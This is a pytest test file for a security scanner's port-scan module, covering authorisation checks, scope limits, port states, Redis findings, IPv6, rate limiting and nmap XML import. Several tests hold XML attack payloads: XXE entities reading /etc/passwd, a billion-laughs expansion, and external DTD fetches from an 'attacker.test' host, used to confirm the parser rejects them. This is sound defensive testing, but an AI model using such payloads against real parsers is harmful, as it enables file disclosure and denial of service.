"""Port scan module: authorisation, scope guard, port states, findings, IPv6, rate limiting, nmap import."""

from __future__ import annotations

import errno
import ipaddress
import socket
import time
from pathlib import Path

import pytest

from test_ports_probes import TinyServer, _http, recv_line
from webcheck_pro.core.context import ScanConfig, ScanContext
from webcheck_pro.core.engine import Scanner
from webcheck_pro.core.models import Severity
from webcheck_pro.core.module import Skip
from webcheck_pro.core.target import Target
from webcheck_pro.modules.security import port_scan as ps
from webcheck_pro.modules.security._nmap_xml import NmapXmlError, in_scope_ports, parse_nmap_xml
from webcheck_pro.modules.security.port_scan import PortScan

FIXTURE = Path(__file__).parent / "ports" / "nmap_sample.xml"


def free_port(host="127.0.0.1") -> int:
    s = socket.socket(socket.AF_INET6 if ":" in host else socket.AF_INET)
    s.bind((host, 0))
    p = s.getsockname()[1]
    s.close()
    return p


def has_ipv6_loopback() -> bool:
    if not socket.has_ipv6:
        return False
    try:
        s = socket.socket(socket.AF_INET6)
        s.bind(("::1", 0))
        s.close()
        return True
    except OSError:
        return False


@pytest.fixture
def servers():
    made = []

    def make(handler, **kw):
        s = TinyServer(handler, **kw)
        made.append(s)
        return s
    yield make
    for s in made:
        s.close()


def web_handler(conn, srv):
    conn.recv(4096)
    conn.sendall(_http(200, headers=[("Server", "Apache/2.4.58 (Ubuntu)")]))


def redis_handler(conn, srv):
    if recv_line(conn) == b"PING\r\n":
        conn.sendall(b"+PONG\r\n")
    if recv_line(conn) == b"INFO server\r\n":
        body = b"redis_version:7.2.4\r\n"
        conn.sendall(b"$%d\r\n%s\r\n" % (len(body), body))


def run_module(url, monkeypatch, ports, *, overrides=None, resolve=None, **cfg_kw):
    monkeypatch.setattr(PortScan, "PORTS", ports)
    monkeypatch.setattr(PortScan, "PROBE_OVERRIDES", overrides or {})
    monkeypatch.setattr(PortScan, "BANNER_TIMEOUT", 1.0)
    if resolve is not None:
        monkeypatch.setattr(PortScan, "_resolve", lambda self: list(resolve))
    nmap_xml = cfg_kw.pop("nmap_xml", None)
    cfg = ScanConfig.for_profile("active", authorized=True, timeout=5, **cfg_kw)
    if nmap_xml is not None:
        cfg.nmap_xml = nmap_xml
    ctx = ScanContext(Target.parse(url), cfg)
    try:
        mod = PortScan(ctx)
        data = mod.run()
        return data, mod.findings if hasattr(mod, "findings") else mod._findings
    finally:
        ctx.close()


def findings_of(mod_findings):
    return {f.title: f for f in mod_findings}


# --------------------------------------------------------------------------------- authorisation --
def test_refused_without_authorisation_or_active_profile(servers):
    srv = servers(web_handler)
    url = f"http://127.0.0.1:{srv.port}/"
    rep = Scanner(url, ScanConfig.for_profile("active", authorized=False), modules=["port_scan"]).run()
    assert rep.results[0].skipped and "authorisation" in rep.results[0].skipped
    rep = Scanner(url, ScanConfig.for_profile("standard", authorized=True), modules=["port_scan"]).run()
    assert rep.results[0].skipped
    for cfg in (ScanConfig.for_profile("active", authorized=False),
                ScanConfig.for_profile("standard", authorized=True)):
        ctx = ScanContext(Target.parse(url), cfg)
        try:
            with pytest.raises(Skip):
                PortScan(ctx).run()
        finally:
            ctx.close()


# ------------------------------------------------------------------------------------ scope guard --
def test_scope_policy_pure():
    sa = ps.scope_addresses
    assert sa(False, ["93.184.216.34", "2606:2800:220:1::1"], None) == (["93.184.216.34", "2606:2800:220:1::1"],
                                                                         [])
    allowed, refused = sa(False, ["10.0.0.5"], None)        # public-looking name -> private address
    assert allowed == [] and "non-public" in refused[0]["reason"]
    allowed, refused = sa(False, ["93.184.216.34", "192.168.1.1", "::ffff:127.0.0.1"], None)
    # compare addresses, not spellings: Python 3.11.9 prints ::ffff:7f00:1, newer versions ::ffff:127.0.0.1
    assert allowed == ["93.184.216.34"] and {ipaddress.ip_address(r["ip"]) for r in refused} == {
        ipaddress.ip_address("192.168.1.1"), ipaddress.ip_address("::ffff:127.0.0.1")}
    assert sa(True, ["127.0.0.1", "::1"], None) == (["127.0.0.1", "::1"], [])   # user typed a private target
    assert sa(True, ["127.0.0.1"], False)[0] == []                               # explicit opt-out
    assert sa(False, ["10.1.2.3", "100.64.0.1", "169.254.169.254"], True)[0] == ["10.1.2.3", "100.64.0.1",
                                                                                 "169.254.169.254"]
    for bad in ("224.0.0.1", "0.0.0.0", "255.255.255.255", "ff02::1"):
        assert sa(True, [bad], True)[0] == [], bad                                # never, even when allowed
    assert sa(False, ["100.64.1.1"], None)[0] == []                               # CGNAT is not public
    assert sa(False, ["not-an-ip"], True)[1][0]["reason"] == "unparsable address"


def test_public_name_resolving_to_loopback_is_refused(servers, monkeypatch):
    srv = servers(web_handler)
    url = f"http://scan-me.example.com:{srv.port}/"
    with pytest.raises(Skip, match="scope policy"):
        run_module(url, monkeypatch, [srv.port], resolve=["127.0.0.1"])
    # explicitly allowed: scanned
    data, _ = run_module(url, monkeypatch, [srv.port], resolve=["127.0.0.1"], allow_private_redirects=True)
    assert [p["port"] for p in data["open"]] == [srv.port]


def test_private_literal_refused_when_private_explicitly_disallowed(servers, monkeypatch):
    srv = servers(web_handler)
    with pytest.raises(Skip, match="scope policy"):
        run_module(f"http://127.0.0.1:{srv.port}/", monkeypatch, [srv.port], allow_private_redirects=False)


def test_only_in_scope_addresses_are_scanned(monkeypatch):
    seen = []

    def fake_scan(self, ip, ports, limiter, deadline, pool):
        seen.append(ip)
        return {"ip": ip, "family": 6 if ":" in ip else 4, "timeout": 0.8, "results": {}, "truncated": False,
                "counts": {"open": 0, "closed": 0, "filtered": 0}, "no_route": False}
    monkeypatch.setattr(PortScan, "_scan_address", fake_scan)
    # documentation/private ranges only: nothing is public, so the whole scan is refused
    with pytest.raises(Skip, match="scope policy"):
        run_module("https://mixed.example.com/", monkeypatch, [443],
                   resolve=["192.0.2.1", "10.0.0.7", "198.51.100.2", "fd00::1", "2001:db8::5"])
    assert seen == []
    data, _ = run_module("https://mixed.example.com/", monkeypatch, [443],
                         resolve=["93.184.216.34", "10.0.0.7", "93.184.216.35", "2606:4700::1111", "fd00::1"])
    assert seen == ["93.184.216.34", "2606:4700::1111"]          # one address per family, public only
    assert {r["ip"] for r in data["refused_addresses"]} == {"10.0.0.7", "fd00::1"}


# ------------------------------------------------------------------------------------ port states --
def test_connect_error_classification():
    assert ps.classify_connect_error(ConnectionRefusedError()) == ("closed", "conn-refused")
    assert ps.classify_connect_error(TimeoutError()) == ("filtered", "no-response")
    assert ps.classify_connect_error(socket.timeout()) == ("filtered", "no-response")
    assert ps.classify_connect_error(OSError(errno.EHOSTUNREACH, "x"))[0] == "filtered"
    assert ps.classify_connect_error(OSError(errno.ENETUNREACH, "x")) == ("filtered", "enetunreach")


def test_open_closed_states_and_backwards_compatible_data(servers, monkeypatch):
    srv = servers(web_handler)
    closed = free_port()
    data, findings = run_module(f"http://127.0.0.1:{srv.port}/", monkeypatch, [srv.port, closed])
    assert data["ip"] == "127.0.0.1" and data["ports_scanned"] == 2 and data["open_count"] == 1
    (entry,) = data["open"]
    assert entry["port"] == srv.port and "Apache/2.4.58" in entry["banner"] and entry["product"] == "Apache"
    assert entry["cpe"].startswith("cpe:2.3:a:apache:http_server:2.4.58")
    addr = data["addresses"][0]
    assert addr["state_counts"] == {"open": 1, "closed": 1, "filtered": 0}
    assert "Service banners disclose software versions" in findings_of(findings)
    assert data["cpes"] == [entry["cpe"]]


# -------------------------------------------------------------------------------------- findings --
def test_unauthenticated_redis_is_critical(servers, monkeypatch):
    web = servers(web_handler)
    redis = servers(redis_handler)
    data, findings = run_module(f"http://127.0.0.1:{web.port}/", monkeypatch, [web.port, redis.port],
                                overrides={redis.port: "redis"})
    f = findings_of(findings)[f"Unauthenticated Redis exposed on port {redis.port}"]
    assert f.severity == Severity.CRITICAL and "answers without authentication" in f.description
    assert data["risky_open"] == [redis.port]
    r = next(e for e in data["open"] if e["port"] == redis.port)
    assert r["detected"] == "redis" and r["version"] == "7.2.4"


def test_finding_severity_rules():
    fs = ps.finding_severity
    assert fs({"port": 6379, "detected": "redis", "confirmed": True, "auth": "none"}, False)[0] == Severity.CRITICAL
    assert fs({"port": 6379, "detected": "redis", "confirmed": True, "auth": "required"},
              False)[0] == Severity.MEDIUM
    assert fs({"port": 6379, "detected": "redis", "confirmed": True, "auth": "protected"}, False)[0] == Severity.LOW
    assert fs({"port": 3306, "detected": "mysql", "confirmed": True, "auth": "host-restricted"},
              False)[0] == Severity.LOW
    # a web server on a database port is not a database exposure
    assert fs({"port": 3306, "detected": "http", "confirmed": True, "auth": "unknown"}, False) is None
    # unconfirmed: reported (with qualifier) unless the host accepts every connection
    sev = fs({"port": 5432, "detected": None, "confirmed": False, "auth": "unknown"}, False)
    assert sev[0] == Severity.HIGH and "not confirmed" in sev[2]
    assert fs({"port": 5432, "detected": None, "confirmed": False, "auth": "unknown"}, True) is None
    # a risky service on a non-standard port is found by its protocol
    assert fs({"port": 7777, "detected": "redis", "confirmed": True, "auth": "none"}, False)[0] == Severity.CRITICAL
    assert fs({"port": 80, "detected": "http", "confirmed": True}, False) is None


def test_backwards_compatible_names():
    assert ps.RISKY[6379] == "Redis" and ps.RISKY[2375] == "Docker Engine API"
    assert ps.clean_banner(b"SSH-2.0-x\x00\x01") == "SSH-2.0-x.."
    assert ps.summarize_banner("HTTP/1.1 200 OK\r\nServer: nginx", True) == "HTTP/1.1 200 OK | Server: nginx"


# --------------------------------------------------------------------------------------- IPv6 --
@pytest.mark.skipif(not has_ipv6_loopback(), reason="no IPv6 loopback")
def test_ipv6_target_and_ipv6_only_gap(servers, monkeypatch):
    v6web = servers(web_handler, host="::1")
    data, _ = run_module(f"http://[::1]:{v6web.port}/", monkeypatch, [v6web.port])
    assert data["open"][0]["family"] == 6 and data["open"][0]["ip"] == "::1"

    # dual-stack name: port open on ::1 but closed on 127.0.0.1 -> IPv6 firewall gap
    v4web = servers(web_handler)
    data, findings = run_module(f"http://localhost:{v4web.port}/", monkeypatch, [v4web.port, v6web.port],
                                resolve=["127.0.0.1", "::1"])
    gap = findings_of(findings).get("Ports open over IPv6 but not over IPv4")
    assert gap is not None and str(v6web.port) in gap.evidence
    assert [a["family"] for a in data["addresses"]] == [4, 6]


# ---------------------------------------------------------------------------------- rate limiting --
def test_rate_limiter_spaces_attempts():
    lim = ps.RateLimiter(50)
    t = time.monotonic()
    for _ in range(11):
        assert lim.wait()
    assert time.monotonic() - t >= 0.18


def test_request_delay_lowers_rate(servers, monkeypatch):
    srv = servers(web_handler)
    data, _ = run_module(f"http://127.0.0.1:{srv.port}/", monkeypatch, [srv.port], request_delay=0.05)
    assert data["rate_per_second"] == pytest.approx(20)


def test_port_spec_from_config(servers, monkeypatch):
    srv = servers(web_handler)
    monkeypatch.setattr(PortScan, "PORTS", [1])
    cfg = ScanConfig.for_profile("active", authorized=True)
    cfg.port_spec = f"{srv.port}"
    ctx = ScanContext(Target.parse(f"http://127.0.0.1:{srv.port}/"), cfg)
    try:
        data = PortScan(ctx).run()
    finally:
        ctx.close()
    assert data["ports_scanned"] == 1 and data["open"][0]["port"] == srv.port
    assert len(ps.port_list("top1000", [])) == 1000 and ps.port_list(None, [5, 6]) == [5, 6]


# ------------------------------------------------------------------------------------- nmap XML --
def test_nmap_xml_parsing():
    rep = parse_nmap_xml(FIXTURE.read_bytes())
    assert rep["scanner"] == "nmap" and rep["version"] == "7.95" and len(rep["hosts"]) == 2
    h = rep["hosts"][0]
    assert h["addresses"] == ["192.0.2.10"] and "www.example.test" in h["hostnames"]
    ssh = h["ports"][0]
    assert (ssh["port"], ssh["state"], ssh["product"], ssh["version"]) == (22, "open", "OpenSSH",
                                                                           "8.9p1 Ubuntu 3ubuntu0.6")
    assert ssh["cpe"] == ["cpe:/a:openbsd:openssh:8.9p1", "cpe:/o:linux:linux_kernel"]
    ports, skipped = in_scope_ports(rep, {"192.0.2.10"})
    assert [p["port"] for p in ports] == [22, 80, 6379] and skipped == 1   # udp + filtered dropped
    # hosts are matched by address only: a shared hostname does not pull 198.51.100.7 into scope
    assert all(p["ip"] == "192.0.2.10" for p in ports)
    assert in_scope_ports(rep, {"203.0.113.1"}) == ([], 2)


@pytest.mark.parametrize("payload", [
    # XXE: external entity
    b'<?xml version="1.0"?><!DOCTYPE nmaprun [<!ENTITY x SYSTEM "file:///etc/passwd">]><nmaprun>&x;</nmaprun>',
    # billion laughs
    b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">]>'
    b'<nmaprun a="&lol2;"/>',
    # parameter entity / external DTD
    b'<?xml version="1.0"?><!DOCTYPE nmaprun SYSTEM "http://attacker.test/evil.dtd"><nmaprun/>',
    b'<?xml version="1.0"?><!DOCTYPE nmaprun [<!ENTITY % p SYSTEM "http://attacker.test/x">%p;]><nmaprun/>',
    # undefined entity, malformed, not nmap
    b'<nmaprun>&undefined;</nmaprun>', b"<nmaprun><host>", b"<html/>",
])
def test_nmap_xml_rejects_unsafe_or_invalid(payload):
    with pytest.raises(NmapXmlError):
        parse_nmap_xml(payload)


def test_nmap_xml_size_and_count_caps():
    with pytest.raises(NmapXmlError, match="larger"):
        parse_nmap_xml(b"<nmaprun/>" + b" " * 100, max_bytes=50)
    many = b"<nmaprun>" + b'<host><address addr="192.0.2.1" addrtype="ipv4"/></host>' * 5000 + b"</nmaprun>"
    with pytest.raises(NmapXmlError, match="hosts"):
        parse_nmap_xml(many)
    ports = b"".join(b'<port protocol="tcp" portid="%d"><state state="open"/></port>' % (i % 65535 + 1)
                     for i in range(6000))
    rep = parse_nmap_xml(b'<nmaprun><host><address addr="192.0.2.1" addrtype="ipv4"/><ports>' + ports +
                         b"</ports></host></nmaprun>")
    assert len(rep["hosts"][0]["ports"]) == 5000
    rep = parse_nmap_xml(b'<nmaprun><host><address addr="not-an-ip" addrtype="ipv4"/>'
                         b'<ports><port protocol="tcp" portid="99999"/></ports></host></nmaprun>')
    assert rep["hosts"][0]["addresses"] == [] and rep["hosts"][0]["ports"] == []


def test_module_imports_nmap_results_in_scope_only(servers, monkeypatch):
    web = servers(web_handler)
    extra = servers(web_handler)          # only known from the nmap file
    gone = free_port()                     # nmap said open, now closed
    xml = (b'<?xml version="1.0"?>\n<!DOCTYPE nmaprun>\n<nmaprun scanner="nmap" version="7.95">'
           b'<host><address addr="127.0.0.1" addrtype="ipv4"/><ports>'
           b'<port protocol="tcp" portid="%d"><state state="open"/><service name="http"/></port>'
           b'<port protocol="tcp" portid="%d"><state state="open"/></port></ports></host>'
           b'<host><address addr="10.9.9.9" addrtype="ipv4"/><ports>'
           b'<port protocol="tcp" portid="22"><state state="open"/></port></ports></host></nmaprun>'
           % (extra.port, gone))
    data, _ = run_module(f"http://127.0.0.1:{web.port}/", monkeypatch, [web.port], nmap_xml=xml)
    imp = data["nmap_import"]
    assert imp["hosts_in_file"] == 2 and imp["out_of_scope_hosts"] == 1
    assert {p["port"] for p in imp["reported_open"]} == {extra.port, gone}
    assert imp["not_open_now"] == [gone]
    assert {e["port"] for e in data["open"]} == {web.port, extra.port}   # verified live, 10.9.9.9 untouched


def test_module_rejects_hostile_nmap_file(servers, monkeypatch, tmp_path):
    web = servers(web_handler)
    evil = tmp_path / "evil.xml"
    evil.write_bytes(b'<!DOCTYPE n [<!ENTITY x SYSTEM "file:///etc/passwd">]><nmaprun>&x;</nmaprun>')
    with pytest.raises(RuntimeError, match="nmap XML import failed"):
        run_module(f"http://127.0.0.1:{web.port}/", monkeypatch, [web.port], nmap_xml=str(evil))


def test_address_family_unavailable_is_reported_not_crashing(monkeypatch):
    real = socket.socket

    def no_v6(family=socket.AF_INET, *a, **kw):
        if family == socket.AF_INET6:
            raise OSError(errno.EAFNOSUPPORT, "Address family not supported")
        return real(family, *a, **kw)
    monkeypatch.setattr(ps.socket, "socket", no_v6)
    cfg = ScanConfig.for_profile("active", authorized=True)
    ctx = ScanContext(Target.parse("http://[::1]:8080/"), cfg)
    try:
        state, reason, sock, _ = PortScan(ctx)._connect("::1", 8080, 0.5)
    finally:
        ctx.close()
    assert (state, reason, sock) == ("filtered", "enetunreach", None)
